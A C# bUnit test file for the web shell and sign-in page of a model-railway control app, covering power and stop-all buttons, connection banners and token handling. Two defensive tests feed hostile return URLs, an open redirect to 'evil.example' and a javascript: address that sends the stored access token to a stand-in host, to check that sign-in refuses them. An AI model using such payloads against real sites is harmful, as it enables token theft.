using AngleSharp.Dom;
using Bunit;
using DCCRailway.Client;
using DCCRailway.Controller.Connections;
using DCCRailway.Controller.Connections.Events;
using DCCRailway.Service.Api;
using DCCRailway.Web.Shell;
using DCCRailway.Web.State;
using DCCRailway.Web.Test.Fakes;
using Microsoft.AspNetCore.Components;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;
using Radzen;

using static DCCRailway.Web.Test.Fakes.EventuallyExtensions;

namespace DCCRailway.Web.Test;

[TestFixture]
public class ShellTests {
    private static readonly TimeSpan Wait = TimeSpan.FromSeconds(5);

    private BunitContext _ctx = null!;
    private FakeControl _control = null!;
    private RailwaySession? _session;

    [SetUp]
    public void SetUp() {
        _ctx = new BunitContext();
        _ctx.JSInterop.Mode = JSRuntimeMode.Loose; // Radzen's notifications reach for JS
        _ctx.Services.AddRadzenComponents();
        _ctx.Services.AddSingleton(TimeProvider.System);
        _ctx.Services.AddSingleton(new DCCRailway.Web.State.StyleChoice(new DCCRailway.Web.Test.Fakes.FakeDeviceStore()));
        _control = new FakeControl();
    }

    [TearDown]
    public async Task TearDown() {
        if (_session is not null) await _session.DisposeAsync();
        await _ctx.DisposeAsync();
        await _control.DisposeAsync();
    }

    // ---- top bar

    [Test]
    public async Task Top_bar_shows_the_layout_name() {
        SetRailway("Chelsea and Balmain", true);
        var cut = await RenderShellAsync();

        var bar = cut.Find(".dcc-heading");
        Assert.Multiple(() => {
            Assert.That(bar.QuerySelector(".dcc-heading-brand")!.TextContent, Does.Contain("DCCRailway"));
            Assert.That(bar.QuerySelector(".dcc-switcher-name")!.TextContent, Is.EqualTo("Chelsea and Balmain"));
            Assert.That(cut.Find("main").TextContent, Does.Contain("The page"), "the page is under the bar");
            Assert.That(cut.FindAll("main"), Has.Count.EqualTo(1));
        });
    }

    [Test]
    public async Task A_layout_with_no_name_is_called_unnamed() {
        SetRailway(null, true);
        var cut = await RenderShellAsync();

        Assert.That(cut.Find(".dcc-switcher-name").TextContent, Is.EqualTo("Unnamed layout"));
    }

    [Test]
    public async Task The_top_bar_shows_the_layout_name_and_follows_a_new_snapshot() {
        SetRailway("Config name", true);
        _control.State = _control.State with { Layout = new LayoutSnapshot("club", "Club layout") };
        var cut = await RenderShellAsync();

        Assert.That(cut.Find(".dcc-switcher-name").TextContent, Is.EqualTo("Club layout"));

        _control.State = _control.State with { Layout = new LayoutSnapshot("home", null) };
        await _control.RaiseAsync(new ServiceRestarted());

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-switcher-name").TextContent, Is.EqualTo("home")), TimeSpan.FromSeconds(5));
    }

    [Test]
    public async Task Power_on_offers_to_turn_power_off() {
        SetRailway("x", true, true);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power on"));
            Assert.That(PowerAction(cut).TextContent.Trim(), Is.EqualTo("Turn power off"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
            Assert.That(Power(cut).HasAttribute("title"), Is.False, "nothing hides in a tooltip");
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { false, null })), Wait);
    }

    [Test]
    public async Task Power_off_offers_to_turn_power_on() {
        SetRailway("x", false, false);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off"));
            Assert.That(PowerAction(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    [Test]
    public async Task Power_not_known_with_connections_offers_to_turn_power_on() {
        SetRailway("x", true, null);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(PowerAction(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    /// <summary>One connection on and one off: no connection reported "off" for the whole layout, so it does not say so.</summary>
    [Test]
    public async Task Power_on_and_off_is_partly_on_and_offers_to_turn_power_on() {
        SetRailway("x", true, false);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power partly on"));
            Assert.That(PowerAction(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    [Test]
    public async Task Power_off_and_not_known_is_not_known() {
        SetRailway("x", false, null);
        var cut = await RenderShellAsync();

        Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
    }

    [Test]
    public async Task Power_partly_on_follows_the_railway() {
        SetRailway("x", true, true);
        var cut = await RenderShellAsync();

        SetRailway("x", true, false); // the fake's reads come from its state; the event says when to read
        await _control.RaiseAsync(new PowerChanged("c1", false));
        cut.WaitForAssertion(() => Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power partly on")), Wait);
        SetRailway("x", false, false);
        await _control.RaiseAsync(new PowerChanged("c0", false));
        cut.WaitForAssertion(() => Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off")), Wait);
    }

    // ---- sign out

    [Test]
    public async Task No_sign_out_when_no_token_is_used() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        Assert.That(cut.FindAll(".dcc-heading .dcc-sign-out"), Is.Empty);
    }

    [Test]
    public async Task Sign_out_forgets_the_token_and_goes_to_sign_in() {
        SetRailway("x", true);
        var tokens = new FakeTokenStore { Token = "s3cret" };
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        Assert.That(_session.Status, Is.EqualTo(SessionStatus.Ready));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status");
        var cut = RenderLayout();

        var signOut = cut.Find(".dcc-heading button.dcc-sign-out");
        Assert.That(signOut.TextContent.Trim(), Is.EqualTo("Sign out"));
        Assert.That(signOut.GetAttribute("type"), Is.EqualTo("button"));
        signOut.Click();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(tokens.Token, Is.Null, "gone from storage");
            Assert.That(() => nav.Uri, Does.StartWith(nav.BaseUri + "sign-in").After(5000, 10));
            Assert.That(_control.Disposed, Is.True);
        });
    }

    [Test]
    public async Task Power_not_known_and_not_pressable_with_no_connections() {
        SetRailway("x");
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.True);
        });
    }

    [Test]
    public async Task The_power_state_describes_the_button() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        // The button shows the state; its name also says what a tap does (the action is in screen-reader text inside it).
        Assert.Multiple(() => {
            Assert.That(Power(cut).Contains(PowerState(cut)), Is.True);
            Assert.That(Power(cut).Contains(PowerAction(cut)), Is.True);
            Assert.That(PowerAction(cut).ClassList, Does.Contain("dcc-sr"));
            Assert.That(Power(cut).HasAttribute("aria-pressed"), Is.False, "an action, not a toggle");
        });
    }

    [Test]
    public async Task The_power_state_follows_the_railway() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        SetRailway("x", false);
        await _control.RaiseAsync(new PowerChanged("c0", false));

        cut.WaitForAssertion(() => Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off"));
            Assert.That(PowerAction(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
        }), Wait);
    }

    [Test]
    public async Task No_snapshot_yet_is_not_known_and_not_an_error() {
        var log = new CapturingLogger<HeadingBar>();
        _ctx.Services.AddSingleton<ILogger<HeadingBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new InvalidOperationException(StateMirror.UnavailableText);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(log.Entries, Is.Empty);
        });
    }

    [Test]
    public async Task Another_failure_to_read_the_railway_is_logged() {
        var log = new CapturingLogger<HeadingBar>();
        _ctx.Services.AddSingleton<ILogger<HeadingBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new NullReferenceException("a bug");
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(log.Entries, Has.Some.Matches<(LogLevel Level, string Message, Exception? Exception)>(e =>
                e.Level == LogLevel.Error && e.Exception is NullReferenceException));
        });
    }

    [Test]
    public async Task A_failure_that_persists_is_logged_once_until_it_clears() {
        var log = new CapturingLogger<HeadingBar>();
        _ctx.Services.AddSingleton<ILogger<HeadingBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new NullReferenceException("a bug");
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new PowerChanged("c0", true));
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(1)), Wait);

        _control.SnapshotError = new NullReferenceException("another bug");
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(2)), Wait);

        _control.SnapshotError = null;
        await _control.RaiseAsync(new PowerChanged("c0", true));
        _control.SnapshotError = new NullReferenceException("another bug");
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(3), "logged again once it had cleared"), Wait);
    }

    [Test]
    public async Task Stop_all_calls_emergency_stop_without_cutting_power() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        var stop = StopAll(cut);
        Assert.That(stop.TextContent.Trim(), Is.EqualTo("Stop all"));
        stop.Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "EmergencyStopAllAsync").Args, Is.EqualTo(new object?[] { false })), Wait);
    }

    [Test]
    public async Task A_stop_all_that_fails_says_why() {
        SetRailway("x", true);
        _control.OnCall = _ => throw new InvalidOperationException("server unavailable");
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail == "server unavailable")), Wait);
        Assert.That(StopAll(cut).HasAttribute("disabled"), Is.False, "still there to press again");
    }

    [Test] // deferred minor of the styling step 2 review: the page went to sign-in and said nothing of the stop
    public async Task A_stop_all_with_a_refused_token_says_it_was_not_sent() {
        SetRailway("x", true);
        _control.OnCall = m => m == "EmergencyStopAllAsync" ? throw new UnauthorizedException("refused") : Task.CompletedTask;
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        // Polled, not waited on the shell: the shell goes to sign-in meanwhile.
        Assert.That(() => Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Summary == "Stop all was not sent"
            && m.Detail == "The server refused this device's access token. Sign in again, or stop the trains at the command station.").After(5000, 10));
    }

    [Test]
    public async Task A_stop_all_that_some_connections_refused_says_which() {
        SetRailway("x", true);
        _control.EmergencyStopFailures = [new CommandFailed("dcc1", "emergency stop", "not answering")];
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail!.Contains("dcc1") && m.Detail.Contains("not answering"))), Wait);
    }

    [Test]
    public async Task A_power_change_that_fails_says_why() {
        SetRailway("x", true);
        _control.OnCall = _ => throw new InvalidOperationException("the command station did not answer");
        var cut = await RenderShellAsync();

        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail == "the command station did not answer")), Wait);
    }

    [Test]
    public async Task While_the_link_is_lost_power_is_disabled_but_stop_all_is_not() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Faulted, "server unavailable"));

        cut.WaitForAssertion(() => Assert.Multiple(() => {
            Assert.That(Power(cut).HasAttribute("disabled"), Is.True);
            Assert.That(StopAll(cut).HasAttribute("disabled"), Is.False);
        }), Wait);
    }

    // ---- link banner

    [Test]
    public async Task Banner_is_absent_when_live_and_present_when_lost() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();
        Assert.That(cut.FindAll(".dcc-banner"), Is.Empty);

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Disconnected, null));

        cut.WaitForAssertion(() => {
            var banner = cut.Find(".dcc-banner");
            Assert.That(banner.TextContent.Trim(), Is.EqualTo("Lost the link to the server. Everything is shown as not known. Trying again."));
            Assert.That(banner.ParentElement!.GetAttribute("role"), Is.EqualTo("status"), "in a status region that is always there, so it is announced");
        }, Wait);

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Connected, null));
        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-banner"), Is.Empty), Wait);
    }

    [Test]
    public async Task Banner_shows_the_restart_reason() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new RestartRequired("turnouts.json: t9 has no connection"));

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-banner").TextContent.Trim(),
            Is.EqualTo("The server needs a restart: turnouts.json: t9 has no connection")), Wait);
    }

    // ---- the layout before the railway is there

    [Test]
    public void While_starting_it_says_connecting() {
        var server = new FakeServerHandler { HoldAuth = new TaskCompletionSource().Task };
        _session = Sessions.New(_control, server);
        _ctx.Services.AddSingleton(_session);

        var cut = RenderLayout();

        Assert.Multiple(() => {
            Assert.That(cut.Find(".dcc-waiting").TextContent, Is.EqualTo("Connecting"));
            Assert.That(cut.Find(".dcc-waiting").ParentElement!.GetAttribute("role"), Is.EqualTo("status"));
            Assert.That(cut.Find(".dcc-waiting").Closest("main.dcc-page"), Is.Not.Null, "padded, and in the main landmark");
            Assert.That(cut.FindAll("main"), Has.Count.EqualTo(1));
            Assert.That(cut.FindAll(".dcc-heading"), Is.Empty);
            Assert.That(cut.Markup, Does.Not.Contain("The page"));
        });
    }

    [Test]
    public void An_unreachable_server_is_said_so() {
        var server = new FakeServerHandler { AuthFailures = int.MaxValue };
        _session = Sessions.New(_control, server);
        _session.RetryInterval = TimeSpan.FromMinutes(1); // stays unreachable while the test looks
        _ctx.Services.AddSingleton(_session);

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-waiting").TextContent, Is.EqualTo("Cannot reach the server. Trying again.")), Wait);
    }

    [Test]
    public void Needing_a_token_goes_to_sign_in_and_remembers_the_page() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status?x=1");

        RenderLayout();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "sign-in?return=" + Uri.EscapeDataString("/status?x=1")).After(5000, 10));
    }

    [Test] // review I3: on the throttle port every page but the driver page (and sign-in) goes to /drive
    public async Task On_the_driver_port_another_page_goes_to_the_driver_page() {
        _session = Sessions.New(_control, new FakeServerHandler { TokenRequired = false, DriverOnly = true });
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status");

        RenderLayout();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "drive").After(5000, 10));
        await Task.CompletedTask;
    }

    [Test]
    public async Task On_the_main_port_a_page_stays_put() {
        _session = await Sessions.ReadyAsync(_ctx, _control);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status");

        RenderLayout();

        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "status"));
        Assert.That(_session.DriverOnly, Is.False);
    }

    [Test]
    public void The_sign_in_page_has_no_shell_and_does_not_navigate_again() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var navigations = 0;
        nav.LocationChanged += (_, _) => navigations++;

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(navigations, Is.EqualTo(0));
            Assert.That(cut.Markup, Does.Contain("The page"));
            Assert.That(cut.FindAll(".dcc-heading"), Is.Empty);
        });
    }

    [Test]
    public void The_sign_in_page_in_another_case_does_not_navigate_either() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("SIGN-IN");
        var navigations = 0;
        nav.LocationChanged += (_, _) => navigations++;

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(navigations, Is.EqualTo(0));
            Assert.That(cut.Markup, Does.Contain("The page"));
        });
    }

    [Test]
    public void The_full_shell_takes_a_link_token() {
        SetRailway("x", true);
        var tokens = new FakeTokenStore();
        _ctx.Services.AddSingleton<ITokenStore>(tokens);
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status#token=s3cret");

        var cut = RenderLayout();

        cut.Eventually(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.Ready)), Wait);
        Assert.That(tokens.Token, Is.EqualTo("s3cret"));
        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "status"));
    }

    [Test]
    public async Task Signing_in_with_no_return_goes_home() {
        var tokens = new FakeTokenStore();
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var cut = _ctx.Render<SignIn>(p => p.Add(s => s.Home, "/"));

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    // ---- sign-in page

    [Test]
    public async Task Sign_in_has_a_labelled_token_field_and_a_button() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));

        var cut = _ctx.Render<SignIn>();

        var input = cut.Find("input");
        var label = cut.Find("label");
        Assert.Multiple(() => {
            Assert.That(input.GetAttribute("type"), Is.EqualTo("password"));
            Assert.That(label.TextContent.Trim(), Is.EqualTo("Access token"));
            Assert.That(label.GetAttribute("for"), Is.EqualTo(input.Id).And.Not.Empty);
            Assert.That(cut.Find("button").TextContent.Trim(), Is.EqualTo("Sign in"));
            Assert.That(cut.FindAll(".dcc-sign-in-message"), Is.Empty);
        });
    }

    [Test]
    public async Task Signing_in_goes_back_to_the_page_asked_for() {
        var tokens = new FakeTokenStore();
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("/status"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "status").After(5000, 10));
        Assert.That(tokens.Token, Is.EqualTo("s3cret"));
    }

    [Test]
    public async Task Signing_in_never_goes_to_another_site() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("//evil.example/x"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    [Test]
    public async Task Signing_in_never_runs_a_script_address() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("/javascript:fetch('//evil/?'+localStorage['dcc.token'])"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    [Test]
    public async Task A_refused_token_is_said_so_on_the_sign_in_page() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("wrong");
        cut.Find("form").Submit();

        cut.WaitForAssertion(() => {
            var message = cut.Find(".dcc-sign-in-message");
            Assert.That(message.TextContent.Trim(), Is.EqualTo("That token was not accepted"));
            Assert.That(message.ParentElement!.GetAttribute("role"), Is.EqualTo("alert"), "in an alert region that is always there");
        }, Wait);
    }

    /// <summary>Loaded directly, the sign-in page waits until the session knows whether a token is needed.</summary>
    [Test]
    public async Task Sign_in_waits_while_the_session_is_starting() {
        var hold = new TaskCompletionSource();
        _session = Sessions.New(_control, new FakeServerHandler { HoldAuth = hold.Task });
        _ctx.Services.AddSingleton(_session);
        var started = _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();

        Assert.Multiple(() => {
            Assert.That(cut.FindAll("form"), Is.Empty, "no token form before it is known to be needed");
            Assert.That(cut.Find(".dcc-waiting").TextContent.Trim(), Is.EqualTo("Connecting"));
            Assert.That(cut.Find(".dcc-waiting").ParentElement!.GetAttribute("role"), Is.EqualTo("status"));
        });
        hold.SetResult();
        await started.WaitAsync(Wait);

        cut.WaitForAssertion(() => Assert.That(cut.FindAll("form"), Has.Count.EqualTo(1)), Wait);
        Assert.That(cut.FindAll(".dcc-waiting"), Is.Empty);
    }

    [Test]
    public async Task Sign_in_goes_to_the_status_page_when_no_token_is_needed() {
        _session = Sessions.New(_control, new FakeServerHandler { TokenRequired = false });
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var cut = _ctx.Render<SignIn>();

        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "status").After(5000, 10));
        Assert.That(cut.FindAll("form"), Is.Empty);
    }

    /// <summary>A second refused attempt clears the message while it runs and says it again, so it is announced again.</summary>
    [Test]
    public async Task A_second_refusal_is_said_again() {
        var server = new FakeServerHandler();
        _session = Sessions.New(_control, server);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();
        cut.Find("input").Change("wrong");
        cut.Find("form").Submit();
        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-sign-in-message"), Has.Count.EqualTo(1)), Wait);

        var hold = new TaskCompletionSource();
        server.HoldAuth = hold.Task;
        cut.Find("input").Change("wrong again");
        cut.Find("form").Submit();

        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-sign-in-message"), Is.Empty, "cleared while the attempt runs"), Wait);
        hold.SetResult();
        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-sign-in-message").TextContent.Trim(), Is.EqualTo("That token was not accepted")), Wait);
    }

    // ---- helpers

    /// <summary>The railway: named <paramref name="name"/>, one connection per power value given (c0, c1, ...).</summary>
    private void SetRailway(string? name, params bool?[] power) {
        var snapshot = FakeControl.SnapshotOf();
        _control.State = snapshot with {
            Config = snapshot.Config with { Name = name },
            Connections = power.Select((p, i) => new ConnectionSnapshot($"c{i}", "Simulator", ConnectionState.Connected, p, null)).ToList()
        };
    }

    // The power button's colour says the state (2026-12-23 refresh): green on, red off, plain partly on or not known.
    [TestCase("on on", "dcc-b--good", "Power on")]
    [TestCase("off off", "dcc-b--danger", "Power off")]
    [TestCase("on off", null, "Power partly on")]
    [TestCase("? ?", null, "Power not known")]
    public async Task The_power_buttons_colour_says_the_state(string power, string? colour, string words) {
        SetRailway("x", power.Split(' ').Select(p => p switch { "on" => true, "off" => (bool?)false, _ => null }).ToArray());
        var cut = await RenderShellAsync();
        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo(words));
            foreach (var c in new[] { "dcc-b--good", "dcc-b--danger" })
                Assert.That(Power(cut).ClassList.Contains(c), Is.EqualTo(c == colour), c);
        });
    }

    [Test]
    public async Task The_brand_has_its_mark() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();
        Assert.That(cut.Find(".dcc-heading-brand svg.dcc-logo").GetAttribute("aria-hidden"), Is.EqualTo("true"), "the name beside it says it");
    }

    private async Task<IRenderedComponent<MainLayout>> RenderShellAsync() {
        _session = await Sessions.ReadyAsync(_ctx, _control);
        return RenderLayout();
    }

    private IRenderedComponent<MainLayout> RenderLayout() =>
        _ctx.Render<MainLayout>(layout => layout.Add(l => l.Body, page => page.AddMarkupContent(0, "<p>The page</p>")));

    private static IElement Power(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-heading button.dcc-power");

    private static IElement PowerState(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-heading .dcc-power-state");

    private static IElement PowerAction(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-heading .dcc-power-action");

    private static IElement StopAll(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-heading button.dcc-stop-all");

    private IReadOnlyList<NotificationMessage> Notifications() => _ctx.Services.GetRequiredService<NotificationService>().Messages.ToList();
}
